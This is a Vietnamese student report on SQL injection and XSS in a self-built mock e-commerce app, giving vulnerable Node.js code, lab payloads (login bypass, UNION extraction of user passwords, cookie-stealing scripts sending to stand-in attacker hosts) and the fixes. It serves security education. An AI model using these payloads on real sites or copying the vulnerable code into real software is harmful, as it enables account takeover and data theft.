# BÁO CÁO ĐỒ ÁN MÔN AN TOÀN THÔNG TIN

---

**Tên đề tài:**
# Phân Tích, Khai Thác và Khắc Phục Lỗ Hổng Bảo Mật SQL Injection và Cross-Site Scripting (XSS) trên Ứng Dụng Thương Mại Điện Tử Giả Lập

---

| Thông tin | Chi tiết |
|---|---|
| **Môn học** | An Toàn Thông Tin / Bảo Mật Web |
| **Giảng viên hướng dẫn** | *(Điền tên GV)* |
| **Sinh viên thực hiện** | *(Điền họ tên)* |
| **Mã sinh viên** | *(Điền MSSV)* |
| **Lớp** | *(Điền lớp)* |
| **Trường** | *(Điền tên trường)* |
| **Năm học** | 2024 - 2025 |

---

> ⚠️ **Tuyên bố về đạo đức:** Toàn bộ nội dung khai thác lỗ hổng trong đồ án này được thực hiện trên ứng dụng giả lập do sinh viên tự xây dựng, trong môi trường cô lập (localhost/Docker). Mục đích hoàn toàn là học tập, nghiên cứu và nâng cao nhận thức bảo mật. Không có bất kỳ hệ thống thật nào bị tấn công hay ảnh hưởng.

---

## MỤC LỤC

- [Chương 1: Tổng Quan Đề Tài](#chương-1-tổng-quan-đề-tài)
- [Chương 2: Cơ Sở Lý Thuyết](#chương-2-cơ-sở-lý-thuyết)
- [Chương 3: Xây Dựng Ứng Dụng TMĐT Giả Lập](#chương-3-xây-dựng-ứng-dụng-tmđt-giả-lập)
- [Chương 4: Thực Nghiệm Khai Thác và Giải Pháp Khắc Phục](#chương-4-thực-nghiệm-khai-thác-và-giải-pháp-khắc-phục)
- [Chương 5: Kết Luận và Hướng Phát Triển](#chương-5-kết-luận-và-hướng-phát-triển)
- [Bảng So Sánh Trước/Sau Khi Vá](#bảng-so-sánh-trướcsau-khi-vá)
- [Câu Hỏi Phản Biện và Đáp Án](#câu-hỏi-phản-biện-và-đáp-án)
- [Kịch Bản Demo Bảo Vệ](#kịch-bản-demo-bảo-vệ)
- [Gợi Ý Ảnh Chụp Minh Họa](#gợi-ý-ảnh-chụp-minh-họa)

---

# Chương 1: Tổng Quan Đề Tài

## 1.1 Giới Thiệu

Trong kỷ nguyên số hóa hiện nay, thương mại điện tử (TMĐT) đã trở thành một phần không thể thiếu trong cuộc sống hàng ngày. Người dùng đặt hàng trực tuyến, thanh toán qua internet và chia sẻ thông tin cá nhân trên các nền tảng mua sắm mỗi ngày. Điều này tạo ra một lượng dữ liệu nhạy cảm khổng lồ — và đi kèm với đó là nguy cơ bảo mật ngày càng cao.

Theo báo cáo của **OWASP (Open Web Application Security Project)** năm 2021, hai trong số những lỗ hổng nguy hiểm nhất trong ứng dụng web vẫn là **SQL Injection** (xếp thứ 3 trong OWASP Top 10) và **Cross-Site Scripting — XSS** (thuộc nhóm Injection, xếp thứ 3). Đây không phải là những lỗ hổng mới — chúng đã tồn tại từ những năm 1990 — nhưng đến nay vẫn tiếp tục gây ra những vụ vi phạm dữ liệu nghiêm trọng trên toàn thế giới.

Câu hỏi đặt ra là: **Tại sao các lỗ hổng đã biết từ lâu vẫn tiếp tục xuất hiện?** Câu trả lời nằm ở việc các lập trình viên, đặc biệt là những người mới bắt đầu, thiếu kiến thức về cách viết code an toàn, hoặc bỏ qua bước kiểm tra bảo mật dưới áp lực của deadline dự án.

Đồ án này được thực hiện nhằm giải quyết vấn đề đó: **Xây dựng một môi trường học tập thực hành an toàn**, nơi sinh viên có thể trực tiếp thấy các lỗ hổng hoạt động như thế nào, hiểu nguyên nhân gốc rễ, và quan trọng hơn — biết cách phòng chống chúng.

## 1.2 Lý Do Chọn Đề Tài

### Tại sao SQL Injection vẫn là mối đe dọa lớn?

SQL Injection là kỹ thuật tấn công cho phép kẻ xấu chèn mã SQL độc hại vào các truy vấn cơ sở dữ liệu của ứng dụng. Kỹ thuật này đã xuất hiện từ năm 1998 nhưng vẫn là một trong những vector tấn công phổ biến nhất vì nhiều lý do:

- **Lập trình viên thiếu kinh nghiệm** thường viết code nối chuỗi trực tiếp mà không suy nghĩ đến hậu quả bảo mật
- **Deadline dự án** khiến bước kiểm tra bảo mật thường bị bỏ qua
- **Công cụ tự động** như `sqlmap` giúp kẻ tấn công khai thác lỗ hổng dễ dàng mà không cần kiến thức sâu
- Hậu quả có thể nghiêm trọng: **rò rỉ toàn bộ cơ sở dữ liệu**, bao gồm thông tin cá nhân, mật khẩu, số thẻ tín dụng của hàng triệu người dùng

*Ví dụ thực tế:* Năm 2008, vụ tấn công vào hệ thống của Heartland Payment Systems bằng SQL Injection đã đánh cắp thông tin của **130 triệu thẻ tín dụng**. Năm 2012, Zappos bị mất dữ liệu của **24 triệu khách hàng** qua lỗ hổng tương tự.

### Tại sao XSS vẫn nguy hiểm?

Cross-Site Scripting (XSS) cho phép kẻ tấn công chèn mã JavaScript vào trang web, thực thi trên trình duyệt của người dùng. Mặc dù không trực tiếp tấn công máy chủ, XSS lại cực kỳ nguy hiểm vì:

- **Đánh cắp session/cookie** → kẻ tấn công có thể mạo danh người dùng
- **Lừa đảo phishing** → tạo form đăng nhập giả mạo trực tiếp trên trang web thật
- **Lây lan tự động** → Stored XSS có thể lây sang tất cả người dùng truy cập trang
- **Bypass Same-Origin Policy** → thực hiện hành động thay mặt người dùng trên cùng domain

*Ví dụ thực tế:* Năm 2011, mạng xã hội Twitter bị tấn công bởi Stored XSS — một đoạn script được nhúng vào tweet, tự động retweet và lây lan với tốc độ hơn **10,000 lần trong vòng vài phút**. Năm 2005, worm Samy đã tấn công MySpace bằng XSS và lây nhiễm hơn **1 triệu tài khoản trong 20 giờ**.

### Lý do chọn ứng dụng TMĐT làm bối cảnh

Ứng dụng TMĐT là một bối cảnh lý tưởng để nghiên cứu vì:
1. Có đầy đủ các chức năng phổ biến: đăng nhập, tìm kiếm, bình luận, giỏ hàng, quản trị
2. Xử lý dữ liệu nhạy cảm: thông tin cá nhân, thanh toán, lịch sử mua hàng
3. Phục vụ nhiều vai trò khác nhau: khách vãng lai, user đã đăng nhập, admin
4. Gần gũi với thực tế, dễ hiểu và dễ demo

## 1.3 Mục Tiêu Đề Tài

### Mục tiêu tổng quát

Phân tích, xây dựng môi trường thực nghiệm và đề xuất giải pháp khắc phục hai lỗ hổng bảo mật nghiêm trọng là SQL Injection và Cross-Site Scripting trên ứng dụng thương mại điện tử giả lập, phục vụ mục đích học tập và nâng cao nhận thức bảo mật.

### Mục tiêu cụ thể

1. **Tìm hiểu lý thuyết** về OWASP Top 10, SQL Injection và XSS (Reflected, Stored, DOM-based)
2. **Xây dựng ứng dụng TMĐT giả lập** (ShopVN) với các chức năng cơ bản: đăng nhập, sản phẩm, tìm kiếm, bình luận, giỏ hàng, admin
3. **Cài cắm có kiểm soát** 6 lỗ hổng bảo mật (3 SQLi + 3 XSS) vào ứng dụng để phục vụ demo
4. **Thực hiện khai thác** từng lỗ hổng trong môi trường lab, ghi lại kết quả quan sát
5. **Triển khai giải pháp khắc phục** bằng Prepared Statement, Output Encoding, CSP, Helmet.js
6. **So sánh trực quan** hành vi của ứng dụng trước và sau khi vá lỗi

## 1.4 Phạm Vi Nghiên Cứu

| Trong phạm vi | Ngoài phạm vi |
|---|---|
| Ứng dụng ShopVN do sinh viên tự xây dựng | Bất kỳ website thật nào |
| Môi trường localhost/Docker | Mạng internet công cộng |
| SQL Injection (3 loại) + XSS (3 loại) | Các lỗ hổng khác (CSRF, IDOR...) |
| Node.js + MySQL + EJS | Các ngôn ngữ/framework khác |
| Demo với công cụ: Burp Suite, Browser DevTools | Công cụ tự động tấn công (sqlmap) |

## 1.5 Phương Pháp Nghiên Cứu

- **Nghiên cứu tài liệu:** OWASP Top 10, OWASP Testing Guide, CWE/CVE database
- **Thực nghiệm có kiểm soát:** Xây dựng môi trường lab, cài cắm lỗ hổng, khai thác thủ công
- **So sánh phân tích:** Đánh giá hiệu quả trước/sau khi vá lỗi
- **Tổng hợp kết quả:** Viết báo cáo, chuẩn bị demo

---

# Chương 2: Cơ Sở Lý Thuyết

## 2.1 OWASP Top 10 là gì?

**OWASP (Open Web Application Security Project)** là một tổ chức phi lợi nhuận quốc tế, chuyên cung cấp hướng dẫn và công cụ bảo mật ứng dụng web miễn phí. Một trong những tài liệu nổi tiếng nhất của OWASP là **OWASP Top 10** — danh sách 10 rủi ro bảo mật quan trọng nhất trong ứng dụng web, được cập nhật định kỳ.

### OWASP Top 10 năm 2021

| # | Rủi ro | Mô tả ngắn |
|---|---|---|
| A01 | Broken Access Control | Kiểm soát phân quyền không đúng |
| A02 | Cryptographic Failures | Mã hóa yếu hoặc thiếu mã hóa |
| **A03** | **Injection** | **SQL Injection, XSS, Command Injection** |
| A04 | Insecure Design | Thiết kế không an toàn từ đầu |
| A05 | Security Misconfiguration | Cấu hình bảo mật sai |
| A06 | Vulnerable Components | Dùng thư viện/framework đã có lỗ hổng |
| A07 | Auth Failures | Xác thực và quản lý session yếu |
| A08 | Software & Data Integrity | Vi phạm toàn vẹn dữ liệu |
| A09 | Security Logging Failures | Ghi log bảo mật không đầy đủ |
| A10 | SSRF | Server-Side Request Forgery |

> **SQL Injection và XSS đều thuộc nhóm A03: Injection** — nhóm rủi ro phổ biến nhất và gây hậu quả nghiêm trọng nhất trong ứng dụng web.

## 2.2 SQL Injection (SQLi)

### 2.2.1 Định nghĩa

**SQL Injection** là một kỹ thuật tấn công mà kẻ xấu chèn các đoạn mã SQL độc hại vào các tham số đầu vào của ứng dụng web. Nếu ứng dụng không xử lý đầu vào đúng cách và nối trực tiếp vào câu truy vấn SQL, kẻ tấn công có thể thay đổi ngữ nghĩa của câu truy vấn, gây ra các hậu quả ngoài ý muốn của người phát triển.

### 2.2.2 Nguyên nhân gốc rễ

Nguyên nhân duy nhất gây ra SQL Injection là **nối chuỗi đầu vào không đáng tin cậy trực tiếp vào câu truy vấn SQL** mà không qua bước làm sạch hay tham số hóa.

```javascript
// ❌ CODE LỖI - String concatenation
const query = "SELECT * FROM users WHERE username = '" + username + "' AND password = '" + password + "'";

// Nếu username = admin'--
// Query thực thi: SELECT * FROM users WHERE username = 'admin'-- ' AND password = '...'
// Dấu -- là comment trong SQL → điều kiện password bị bỏ qua!
```

### 2.2.3 Các loại SQL Injection

| Loại | Cơ chế | Khi nào xảy ra |
|---|---|---|
| **In-band SQLi (Classic)** | Kết quả trả về trực tiếp qua ứng dụng | App hiển thị kết quả query |
| **Error-based** | Dựa vào thông báo lỗi để trích xuất thông tin | App hiển thị lỗi DB |
| **Union-based** | Dùng UNION để nối thêm query khác | App hiển thị nhiều cột |
| **Blind SQLi** | Không thấy kết quả trực tiếp, suy luận qua True/False | App không hiển thị lỗi |
| **Time-based** | Dùng hàm thời gian (SLEEP) để suy luận | Khi blind SQLi không hiệu quả |

### 2.2.4 Hậu quả của SQL Injection

- **Bỏ qua xác thực (Authentication Bypass):** Đăng nhập không cần mật khẩu
- **Truy xuất dữ liệu:** Đọc toàn bộ bảng users, orders, payments
- **Sửa đổi/Xóa dữ liệu:** UPDATE/DELETE không được ủy quyền
- **Thực thi lệnh hệ thống:** Qua `xp_cmdshell` (SQL Server) hoặc `INTO OUTFILE` (MySQL)
- **Leo thang đặc quyền:** Từ user thường lên admin

### 2.2.5 Biện pháp phòng chống

1. **Prepared Statements / Parameterized Queries** (Hiệu quả nhất)
2. **Stored Procedures an toàn**
3. **ORM với parameterized queries** (Sequelize, Hibernate)
4. **Input Validation và Whitelist**
5. **Principle of Least Privilege** cho tài khoản DB
6. **WAF (Web Application Firewall)**

```javascript
// ✅ CODE AN TOÀN - Prepared Statement
const query = "SELECT * FROM users WHERE username = ? AND password = ?";
db.query(query, [username, password], callback);
// mysql2 tự động escape ký tự đặc biệt → SQLi không thể xảy ra
```

## 2.3 Cross-Site Scripting (XSS)

### 2.3.1 Định nghĩa

**Cross-Site Scripting (XSS)** là một lỗ hổng bảo mật cho phép kẻ tấn công chèn các đoạn mã JavaScript (hoặc HTML) độc hại vào trang web. Khi người dùng khác truy cập trang đó, mã độc sẽ được trình duyệt của họ thực thi với đầy đủ quyền hạn của trang web đó.

> **Khác biệt cốt lõi với SQLi:** SQL Injection tấn công máy chủ/database, còn XSS tấn công **người dùng cuối** thông qua trình duyệt của họ.

### 2.3.2 Nguyên nhân gốc rễ

XSS xảy ra khi ứng dụng **hiển thị dữ liệu người dùng mà không mã hóa (encode) HTML** trước khi đưa ra trình duyệt.

```html
<!-- ❌ Nguy hiểm: Render raw HTML -->
<p>Bạn tìm kiếm: <%- searchTerm %></p>
<!-- Nếu searchTerm = <script>alert(1)</script> → JS được thực thi! -->

<!-- ✅ An toàn: HTML-encode output -->
<p>Bạn tìm kiếm: <%= searchTerm %></p>
<!-- EJS tự encode: < → &lt; > → &gt; → JS bị vô hiệu hóa -->
```

### 2.3.3 Ba loại XSS chính

#### A. Reflected XSS (XSS Phản chiếu)

- **Cơ chế:** Payload XSS được gửi qua URL/form → server phản chiếu lại trong response → thực thi ngay trên trình duyệt nạn nhân
- **Đặc điểm:** Không lưu trong DB, cần lừa nạn nhân click vào link độc
- **Ví dụ:** URL: `/search?q=<script>alert(document.cookie)</script>`
- **Nguy cơ:** Phishing, đánh cắp session token qua link giả mạo

#### B. Stored XSS (XSS Lưu trữ) — Nguy hiểm nhất

- **Cơ chế:** Payload được lưu vào database → bất kỳ ai xem trang đó đều bị tấn công
- **Đặc điểm:** Lây lan tự động, không cần tương tác thêm từ attacker
- **Ví dụ:** Nhúng script vào comment sản phẩm
- **Nguy cơ:** Mọi người xem bình luận đều bị tấn công, kể cả admin

#### C. DOM-based XSS

- **Cơ chế:** Payload được xử lý hoàn toàn ở phía client (JavaScript), không qua server
- **Đặc điểm:** Server không thể phát hiện, WAF khó chặn
- **Ví dụ:** `document.getElementById('msg').innerHTML = location.hash`
- **Nguy cơ:** Khó phát hiện hơn, bypass nhiều biện pháp bảo mật phía server

### 2.3.4 Hậu quả của XSS

| Hậu quả | Mô tả | Ví dụ payload |
|---|---|---|
| Đánh cắp session | Lấy cookie session gửi về server attacker | `fetch('//evil.com?c='+document.cookie)` |
| Keylogging | Ghi lại phím gõ của nạn nhân | Ghi lại username/password |
| Phishing | Tạo form giả mạo ngay trên trang thật | Overlay form đăng nhập giả |
| Defacement | Thay đổi nội dung trang web | Sửa DOM thay thế nội dung |
| Drive-by Download | Tự động tải malware | Redirect đến trang tải virus |
| CSRF bypass | Thực hiện hành động thay mặt nạn nhân | Gửi request với session hợp lệ |

### 2.3.5 Biện pháp phòng chống XSS

1. **Output Encoding** (Quan trọng nhất): Luôn HTML-encode khi hiển thị dữ liệu người dùng
2. **Input Sanitization**: Loại bỏ/encode ký tự đặc biệt ở đầu vào
3. **Content Security Policy (CSP)**: Giới hạn nguồn script được phép thực thi
4. **HTTPOnly Cookie**: Cookie không thể đọc bằng JavaScript → bảo vệ khi XSS xảy ra
5. **Tránh `innerHTML`**: Dùng `textContent` hoặc DOMPurify
6. **Thư viện sanitize**: DOMPurify, xss (npm), OWASP Java HTML Sanitizer

---

# Chương 3: Xây Dựng Ứng Dụng TMĐT Giả Lập

## 3.1 Tổng Quan Hệ Thống

**Tên hệ thống:** ShopVN — Cửa hàng công nghệ trực tuyến (giả lập)

**Mục đích:** Tạo môi trường thực nghiệm có đầy đủ các chức năng TMĐT thực tế, trong đó có cài cắm các lỗ hổng bảo mật có kiểm soát để phục vụ demo trong lab.

**Hai phiên bản song song:**
- 🔴 **ShopVN Vulnerable** (port 3000): Phiên bản có 6 lỗ hổng cố ý
- ✅ **ShopVN Secure** (port 3001): Phiên bản đã vá các lỗ hổng trong phạm vi kiểm thử (SQLi, XSS)

## 3.2 Công Nghệ Sử Dụng

| Thành phần | Công nghệ | Lý do chọn |
|---|---|---|
| Runtime | Node.js 18 | Phổ biến, dễ học, cú pháp rõ ràng |
| Web Framework | Express.js 4 | Nhẹ, flexible, dễ thêm bớt route |
| Template Engine | EJS | Dễ thấy lỗi XSS (`<%-` vs `<%=`) |
| Database | MySQL 8.0 | Phổ biến nhất, dễ demo SQLi |
| Container | Docker + Docker Compose | Dễ setup, tái tạo môi trường |
| Bảo mật (Secure) | Helmet.js, express-session, express-validator, xss | Các thư viện bảo mật chuẩn |
| Kiểm thử | Burp Suite Community, Chrome DevTools | Miễn phí, dễ dùng |

## 3.3 Kiến Trúc Hệ Thống

```
Người dùng (Browser)
        │
        │ HTTP Request
        ▼
[Express.js App]
  ├── Routes (app.js)
  │     ├── GET / → Trang chủ
  │     ├── POST /login → Xác thực
  │     ├── GET /search → Tìm kiếm
  │     ├── GET /product/:id → Chi tiết
  │     ├── POST /comment → Bình luận
  │     └── GET /admin → Quản trị
  │
  ├── Views (EJS Templates)
  │     ├── index.ejs, login.ejs, products.ejs
  │     ├── product.ejs, search.ejs, admin.ejs
  │     └── cart.ejs, dom-xss.ejs
  │
  └── MySQL Database
        ├── users (id, username, password, role)
        ├── products (id, name, description, price)
        ├── categories (id, name)
        ├── comments (id, product_id, content)
        └── orders + order_items
```

## 3.4 Cơ Sở Dữ Liệu

### Sơ đồ bảng (ERD đơn giản)

```
users (id, username, password, email, full_name, role, created_at)
   │
   └──< orders (id, user_id, customer_name, total_price, status)
              │
              └──< order_items (id, order_id, product_id, quantity, price)

categories (id, name, icon)
   │
   └──< products (id, category_id, name, description, price, stock)
              │
              └──< comments (id, product_id, author_name, content, rating)
```

### Dữ liệu mẫu

- **4 tài khoản:** 1 admin + 3 khách hàng
- **4 danh mục:** Điện thoại, Laptop, Phụ kiện, Đồng hồ
- **11 sản phẩm:** iPhone 15, Samsung S24, MacBook Air M2, Dell XPS...
- **6 bình luận** mẫu bình thường (chưa có XSS)
- **5 đơn hàng** mẫu với nhiều trạng thái khác nhau

## 3.5 Các Chức Năng Chính

| Chức năng | Đường dẫn | Vai trò | Lỗ hổng (Vulnerable) |
|---|---|---|---|
| Trang chủ | GET / | Tất cả | Hiển thị Stored XSS từ comment |
| Đăng nhập | GET/POST /login | Tất cả | ⚠️ SQL Injection |
| Đăng ký | GET/POST /register | Khách | Không hash password |
| Danh sách SP | GET /products | Tất cả | — |
| Chi tiết SP | GET /product/:id | Tất cả | ⚠️ SQL Injection (Union) |
| Tìm kiếm | GET /search | Tất cả | ⚠️ SQLi + Reflected XSS |
| Bình luận | POST /comment | Tất cả | ⚠️ Stored XSS |
| Giỏ hàng | GET /cart | Tất cả | — |
| Đặt hàng | POST /checkout | Tất cả | — |
| Admin | GET /admin | Admin | ⚠️ SQLi (filter) |
| DOM XSS Demo | GET /welcome | Tất cả | ⚠️ DOM XSS |

## 3.6 Vai Trò Người Dùng

```
Khách vãng lai
  → Xem sản phẩm, tìm kiếm, thêm vào giỏ, đặt hàng
  → Viết bình luận (ẩn danh)
  → KHÔNG: Xem trang admin

Khách hàng (đã đăng ký)
  → Tất cả quyền của khách vãng lai
  → Bình luận với tên tài khoản
  → Xem lịch sử đơn hàng

Admin
  → Tất cả quyền của khách hàng
  → Xem dashboard tổng quan
  → Quản lý đơn hàng và người dùng
```

---

# Chương 4: Thực Nghiệm Khai Thác và Giải Pháp Khắc Phục

> ⚠️ **Nhắc nhở:** Tất cả các thử nghiệm dưới đây được thực hiện trên ứng dụng ShopVN Vulnerable chạy tại `http://localhost:3000`, trong môi trường Docker/local hoàn toàn cô lập.

## 4.1 Kịch Bản 1: SQL Injection — Form Đăng Nhập

### 4.1.1 Mô tả lỗ hổng

Form đăng nhập tại `/login` xử lý username và password bằng cách nối chuỗi trực tiếp vào câu truy vấn SQL, không sử dụng prepared statement.

### 4.1.2 Code dễ bị lỗi

```javascript
// ❌ VULNERABLE CODE (app-vulnerable/app.js, dòng ~67)
app.post('/login', (req, res) => {
    const { username, password } = req.body;
    
    // Nối chuỗi trực tiếp - cực kỳ nguy hiểm!
    const query = `SELECT * FROM users 
                   WHERE username = '${username}' 
                   AND password = '${password}'`;
    
    db.query(query, (err, results) => {
        if (results.length > 0) {
            // Đăng nhập thành công
            res.cookie('user', ...);
            res.redirect('/');
        }
    });
});
```

**Template hiển thị lỗi DB (❌ cũng nguy hiểm):**
```javascript
return res.render('login', { error: 'Lỗi DB: ' + err.message });
// → Lộ thông tin cấu trúc database cho kẻ tấn công!
```

### 4.1.3 Payload khai thác trong lab

**Payload 1: Bypass đăng nhập admin (không cần biết mật khẩu)**
```
Username: admin'--
Password: anything123
```

Query thực thi:
```sql
SELECT * FROM users WHERE username = 'admin'-- ' AND password = 'anything123'
```
`--` là ký tự comment trong SQL → điều kiện `AND password = '...'` bị bỏ qua!

**Payload 2: Đăng nhập với user bất kỳ**
```
Username: ' OR '1'='1'-- 
Password: anything
```

Query thực thi:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1'-- ' AND password = '...'
```
`OR '1'='1'` luôn đúng → lấy user đầu tiên trong bảng (thường là admin)

**Payload 3: Lấy user thứ N**
```
Username: ' OR 1=1 LIMIT 1 OFFSET 2-- 
```

### 4.1.4 Kết quả quan sát được

- **Trước khi tấn công:** Form yêu cầu đúng username và password
- **Sau khi nhập payload:** Đăng nhập thành công với quyền admin mà không cần biết mật khẩu thật
- **Console server** in ra câu query bị injection để làm bằng chứng trong báo cáo

> 📸 **Chụp ảnh:** Form login → nhập payload → kết quả đăng nhập thành công

### 4.1.5 Mức độ ảnh hưởng

**Nghiêm trọng (Critical — CVSS 9.8 — Ước lượng trong phạm vi lab)**

*Lưu ý: Điểm CVSS trong báo cáo này là điểm đánh giá tham khảo dựa trên kịch bản lab, không đại diện cho toàn bộ hệ thống thực tế. CVSS phụ thuộc rất nhiều vào ngữ cảnh như: hệ thống có kết nối internet công cộng không, có dữ liệu thật không, có phân quyền hay xác thực 2 lớp bổ sung không.*

- Kẻ tấn công có thể đăng nhập vào bất kỳ tài khoản nào (kể cả admin)
- Truy cập toàn bộ dữ liệu của hệ thống
- Thực hiện các thao tác quản trị trái phép

### 4.1.6 Giải pháp khắc phục

**✅ Sử dụng Prepared Statement (Parameterized Query):**

```javascript
// ✅ SECURE CODE (app-secure/app.js)
app.post('/login',
    // Bước 1: Validate input
    body('username').trim().notEmpty().isLength({ max: 50 }).escape(),
    body('password').notEmpty().isLength({ max: 100 }),
    
    (req, res) => {
        const { username, password } = req.body;
        
        // Bước 2: Prepared Statement với ? placeholder
        const query = 'SELECT * FROM users WHERE username = ?';
        db.query(query, [username], (err, results) => {
            // mysql2 tự escape ký tự đặc biệt
            // Dù username = "admin'--" vẫn được xử lý an toàn!
            
            // Bước 3: Verify password riêng (không đặt trong SQL)
            if (results.length > 0 && password === results[0].password) {
                // ...
            }
            
            // Bước 4: Không lộ lỗi DB
            if (err) {
                console.error('[Internal]', err.code); // Log nội bộ
                return res.render('login', { error: 'Lỗi máy chủ. Thử lại sau.' });
            }
        });
    }
);
```

### 4.1.7 Kết quả sau khi vá

- Payload `admin'--` được xử lý an toàn: MySQL tìm kiếm username = `admin'--` (chuỗi literal)
- Không có tài khoản nào có username là `admin'--` → đăng nhập thất bại
- Server log chỉ ghi code lỗi (không lộ chi tiết cho user)

---

## 4.2 Kịch Bản 2: SQL Injection — Tìm Kiếm Sản Phẩm

### 4.2.1 Mô tả lỗ hổng

Chức năng tìm kiếm tại `GET /search?q=` nối chuỗi từ khóa trực tiếp vào LIKE clause của SQL query.

### 4.2.2 Code dễ bị lỗi

```javascript
// ❌ VULNERABLE CODE
app.get('/search', (req, res) => {
    const q = req.query.q || '';
    
    const query = `SELECT p.*, c.name AS category_name 
                   FROM products p 
                   LEFT JOIN categories c ON p.category_id = c.id 
                   WHERE p.name LIKE '%${q}%' OR p.description LIKE '%${q}%'`;
    
    db.query(query, (err, results) => {
        // ...
    });
});
```

### 4.2.3 Payload khai thác — Union-based SQLi

**Mục tiêu:** Trích xuất bảng `users` (username và password)

```
URL: /search?q=%' UNION SELECT 1,2,username,password,email,full_name,role,8,9,10 FROM users-- -
```

Query thực thi:
```sql
SELECT p.*, c.name AS category_name 
FROM products p LEFT JOIN categories c ON p.category_id = c.id
WHERE p.name LIKE '%%' UNION SELECT 1,2,username,password,email,full_name,role,8,9,10 FROM users-- -%'
OR p.description LIKE '%...%'
```

**Kết quả:** Trang tìm kiếm hiển thị danh sách username và password (plain-text) của tất cả người dùng thay vì sản phẩm!

### 4.2.4 Biện pháp khắc phục

```javascript
// ✅ SECURE CODE
app.get('/search',
    query('q').optional().trim().isLength({ max: 200 }),
    (req, res) => {
        const q = req.query.q || '';
        
        // Prepared Statement với LIKE an toàn
        const queryStr = `SELECT p.*, c.name AS category_name 
                          FROM products p 
                          LEFT JOIN categories c ON p.category_id = c.id 
                          WHERE p.name LIKE ? OR p.description LIKE ?`;
        
        const searchTerm = `%${q}%`;
        db.query(queryStr, [searchTerm, searchTerm], ...);
        // mysql2 tự escape ký tự % ' " trong q
    }
);
```

---

## 4.3 Kịch Bản 3: SQL Injection — Chi Tiết Sản Phẩm (Union-based)

### 4.3.1 Mô tả lỗ hổng

Trang chi tiết sản phẩm `GET /product/:id` lấy tham số `id` từ URL và nối trực tiếp vào WHERE clause mà không kiểm tra kiểu dữ liệu.

### 4.3.2 Code dễ bị lỗi

```javascript
// ❌ VULNERABLE
app.get('/product/:id', (req, res) => {
    const id = req.params.id; // Không parseInt, không validate!
    
    const query = `SELECT p.*, c.name AS category_name 
                   FROM products p 
                   LEFT JOIN categories c ON p.category_id = c.id 
                   WHERE p.id = ${id}`;  // Nối thẳng!
    
    db.query(query, ...);
});
```

### 4.3.3 Payload khai thác

**Payload 1 — Error-based (khám phá cấu trúc DB):**
```
URL: /product/1 AND EXTRACTVALUE(1,CONCAT(0x7e,@@version))
```
→ MySQL trả về lỗi chứa thông tin phiên bản

**Payload 2 — Union-based (lấy dữ liệu user):**
```
URL: /product/0 UNION SELECT 1,2,username,password,email,full_name,role,8,9,10,11 FROM users-- -
```
→ Hiển thị dữ liệu bảng users thay vì thông tin sản phẩm

### 4.3.4 Biện pháp khắc phục

```javascript
// ✅ SECURE CODE
app.get('/product/:id',
    param('id').isInt({ min: 1 }).toInt(), // Chỉ chấp nhận số nguyên dương
    (req, res) => {
        const errors = validationResult(req);
        if (!errors.isEmpty()) {
            return res.status(400).render('error', { message: 'ID không hợp lệ!' });
        }
        
        const id = req.params.id; // Đã là số nguyên sau .toInt()
        
        // Prepared Statement
        db.query(
            'SELECT * FROM products WHERE id = ?',
            [id],
            ...
        );
    }
);
```

**Tại sao an toàn:** Dù kẻ tấn công gửi `/product/0 UNION SELECT...`, bước `.isInt()` sẽ từ chối vì chuỗi này không phải số nguyên → request bị chặn trước khi đến database.

---

## 4.4 Kịch Bản 4: Stored XSS — Bình Luận Sản Phẩm

### 4.4.1 Mô tả lỗ hổng

Form bình luận tại `POST /comment` lưu nội dung comment vào database mà không sanitize. Khi render, template dùng `<%- content %>` (unescaped) thay vì `<%= content %>` (escaped), cho phép HTML/JS được thực thi trực tiếp.

### 4.4.2 Code dễ bị lỗi

```javascript
// Backend: Lưu content raw (KHÔNG sanitize) - ❌
app.post('/comment', (req, res) => {
    const { content } = req.body;
    // Lưu thẳng vào DB, không kiểm tra
    db.query('INSERT INTO comments (..., content) VALUES (..., ?)', [content], ...);
});
```

```html
<!-- Template: Render unescaped HTML - ❌ -->
<div class="comment-content"><%- comment.content %></div>
<!-- <%- %> = Raw HTML output → XSS! -->
<!-- <%= %> = HTML-encoded output → An toàn -->
```

### 4.4.3 Payload khai thác

**Payload cơ bản (Alert popup):**
```html
<script>alert('Stored XSS - ShopVN bị hack!')</script>
```

**Payload đánh cắp cookie:**
```html
<script>
  var img = new Image();
  img.src = 'http://attacker-server.com/steal?cookie=' + document.cookie;
</script>
```

**Payload redirect phishing:**
```html
<script>
  window.location = 'http://fake-shopvn.com/login';
</script>
```

**Payload dùng img tag (bypass filter cơ bản):**
```html
<img src="x" onerror="alert('XSS via img tag!')">
```

### 4.4.4 Kết quả quan sát được

1. Nhập payload vào form bình luận → submit
2. Payload được lưu vào database
3. **Bất kỳ người dùng nào** (kể cả admin) truy cập trang sản phẩm đó đều bị popup alert
4. Nếu dùng payload đánh cắp cookie, server attacker sẽ nhận được cookie session

> ⚠️ **Đây là lý do Stored XSS nguy hiểm hơn Reflected XSS:** Không cần lừa từng nạn nhân click link — mọi người xem trang đều bị tấn công!

### 4.4.5 Biện pháp khắc phục

**✅ Phương pháp 1: Output Encoding (Bắt buộc)**
```html
<!-- Đổi <%- %> thành <%= %> trong EJS -->
<div class="comment-content"><%= comment.content %></div>

<!-- EJS tự động encode: -->
<!-- < → &lt; -->
<!-- > → &gt; -->
<!-- " → &quot; -->
<!-- & → &amp; -->
<!-- Payload <script>alert(1)</script> → hiển thị như text, không thực thi -->
```

**✅ Phương pháp 2: Input Sanitization (Defense in depth)**
```javascript
// Validate và sanitize ở backend
body('content').trim().notEmpty().isLength({ max: 1000 }).escape(),

// Hoặc dùng thư viện xss chuyên dụng
const xss = require('xss');
const sanitizedContent = xss(content);
// <script>alert(1)</script> → &lt;script&gt;alert(1)&lt;/script&gt;
```

**✅ Phương pháp 3: Content Security Policy (CSP)**
```javascript
// Helmet.js tự thêm CSP header
app.use(helmet({
    contentSecurityPolicy: {
        directives: {
            defaultSrc: ["'self'"],
            scriptSrc: ["'self'"], // Chỉ cho phép script từ cùng domain
            objectSrc: ["'none'"],
        }
    }
}));
// Ngay cả khi XSS payload vào được, CSP ngăn nó thực thi
```

*Lưu ý khi báo cáo:* Trong môi trường lab, CSP được sử dụng như một lớp phòng thủ bổ sung (defense-in-depth). Biện pháp chính để phòng chống XSS vẫn là **output encoding** (sử dụng `<%= %>`) và **tránh sử dụng innerHTML** (thay bằng `textContent`). Trong môi trường thực tế (production), hệ thống cần loại bỏ hoàn toàn các cấu hình lỏng lẻo như `unsafe-inline` (nếu có) và bắt buộc chuyển tất cả JavaScript sang các file `.js` riêng biệt để CSP kiểm soát hiệu quả nhất.

---

